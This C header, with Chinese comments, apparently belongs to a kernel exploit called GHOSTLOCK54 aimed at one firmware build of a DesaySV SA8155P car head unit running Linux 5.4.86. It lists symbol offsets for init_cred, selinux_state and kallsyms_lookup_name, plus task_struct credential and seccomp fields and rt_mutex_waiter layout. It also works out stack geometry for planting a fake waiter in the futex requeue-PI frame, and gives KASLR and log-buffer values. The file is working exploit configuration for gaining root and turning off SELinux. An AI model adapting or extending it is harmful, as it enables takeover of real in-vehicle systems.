/* kernel_offsets.h -- DesaySV g7ph_t18p / SA8155P / 5.4.86-qgki
 *                    build eng.ici2.20251225.204304 (user/dev-keys)
 *
 * 由 boot_a/boot.img 抽出 kernel Image -> vmlinux-to-elf -> 符号表直接读出，
 * 结构体/栈几何由 capstone 反汇编逐条核对，与原 ET build 实现完全一致，
 * 因此仅替换 8 个符号偏移，其余常量沿用。
 *
 * 所有符号偏移 = 符号地址 - _text(0xffffffc010080000)
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_H
#define GHOSTLOCK54_KERNEL_OFFSETS_H

#include <stdint.h>

#define LINK_TEXT UINT64_C(0xffffffc010080000)

/* ---- 符号偏移（本 build 实测） -------------------------------------- */
#define OFF_INIT_TASK             UINT64_C(0x022212C0) /* init_task            */
#define OFF_INIT_CRED             UINT64_C(0x0222CC00) /* init_cred            */
#define OFF_SELINUX_STATE         UINT64_C(0x023EA258) /* selinux_state        */
#define OFF_LOG_BUF               UINT64_C(0x02390AEC) /* __log_buf            */
#define OFF_TASK_STATE            UINT64_C(0x04CB5A8)  /* task_state()         */
#define OFF_FUTEX_WAIT_REQUEUE_PI UINT64_C(0x02C0AE4)  /* futex_wait_requeue_pi*/
#define OFF_KALLSYMS_LOOKUP_NAME  UINT64_C(0x02CFCBC)  /* kallsyms_lookup_name */
#define OFF_SEL_READ_ENFORCE      UINT64_C(0x06912D0)  /* sel_read_enforce()   */

/* selinux_state 字段：sel_read_enforce 内
 *   ldr x8,[file+0x20] -> [x8+0x28] -> [x8+0x3f0] -> [x8+0x68]
 *   ldrb w3,[x8,#1]        ; +0x58 处取 enforcing，x8 即 selinux_state
 * 同 build 的 avc_denied / sel_write_enforce 亦为 +1，确认。 */
#define SELINUX_ENFORCING_OFF     UINT64_C(0x1)

/* ---- task_struct 字段（commit_creds / __secure_computing /
 *      remove_waiter 反汇编确认，与本 build 一致） --------------------- */
#define TASK_PI_LOCK              UINT64_C(0x80C)
#define TASK_PI_WAITERS           UINT64_C(0x818)
#define TASK_PI_WAITERS_LEFTMOST  UINT64_C(0x820)
#define TASK_PI_BLOCKED_ON        UINT64_C(0x830)
#define TASK_CRED                 UINT64_C(0x740)
#define TASK_REAL_CRED            UINT64_C(0x738)
#define TASK_SECCOMP              UINT64_C(0x7E8)

/* ---- rt_mutex_waiter 布局（5.4） ------------------------------------- */
#define WAITER_TREE_ENTRY         UINT64_C(0x00)
#define WAITER_PI_TREE_ENTRY      UINT64_C(0x18)
#define WAITER_TASK               UINT64_C(0x30)
#define WAITER_LOCK               UINT64_C(0x38)
#define WAITER_PRIO               UINT64_C(0x40)
#define WAITER_DEADLINE           UINT64_C(0x48)
#define WAITER_SIZE               UINT64_C(0x50)

/* ---- 栈几何（本 build 反汇编逐帧核对，与原 ET build 完全一致） -----
 * 设 H = el0_svc_common 入口 sp（= __arm64_sys_futex 入口之上 +0x230）：
 *   el0_svc_handler      stp x29,x30,[sp,#-0x10]!
 *   el0_svc_common       stp x29,x30,[sp,#-0x40]!
 *   __arm64_sys_futex    sub sp,#0x70        (0x2C108C)
 *   do_futex             sub sp,#0x20        (0x2BD968)
 *   futex_wait_requeue_pi sub sp,#0x1A0      (0x2C0AE4)
 *     rt_mutex_init_waiter(&waiter) 的参数 = sp+0x98  (0x340BE8: add x0,sp,#0x98)
 *   => waiter = H - 0x230 + 0x98 = H - 0x198
 *
 *   __arm64_sys_rt_sigreturn  stp [sp,#-0x30]!   (0x1D92AC)
 *   restore_sigframe          sub sp,#0x60      (0x1D9368)
 *   restore_fpsimd_context    stp [sp,#-0x30]! + sub sp,#0x220  (0x1DADCC)
 *     memset(sp,0,0x210) / copy_from_user 目标 = sp
 *   => fpsimd 缓冲 = H - (0x30+0x60+0x30+0x220) = H - 0x2E0
 *
 *   (H - 0x2E0) + X = H - 0x198  =>  X = 0x148
 */
#define STACK_H_LOW14             UINT64_C(0x3E70)
#define WAITER_FROM_H             UINT64_C(0x198)
#define FPSIMD_BASE_FROM_H        UINT64_C(0x2E0)
#define STAMP_VREGS_OFF           UINT64_C(0x148)
#define FAKE_LOCK_FROM_H          UINT64_C(0x2D8)
#define FAKE_LOCK_VREGS_OFF       UINT64_C(0x08)
#define FAKE_LOCK_SPAN            UINT64_C(0x58)

/* KASLR：_text = image_base + 0x80000（本 build _text 低21位 = 0x80000）。
 * 注意：leak 侧只用 64 KiB 对齐做过滤，bootloader 实际粒度可能是 64 KiB，
 * 故把 main.c 的 2 MiB 硬校验放宽为 64 KiB 对齐（见 main.c 补丁）。 */
#define TEXT_LOW21                UINT64_C(0x80000)
#define SELINUX_STATE_LOW21       UINT64_C(0x1EA258)
#define SEL_READ_ENFORCE_SAMPLE_LOW21 UINT64_C(0x91328) /* fun+0x58 处 */

/* __log_buf 0x40000 字节；write_value 落在 buffer 内且低 16 位为 0。
 * 本 build: (0x2390AEC + 0xFFFF) & ~0xFFFF = 0x23A0000（byte3=0x02 非 0） */
#define LOG_BUF_SIZE              UINT64_C(0x40000)

#endif /* GHOSTLOCK54_KERNEL_OFFSETS_H */
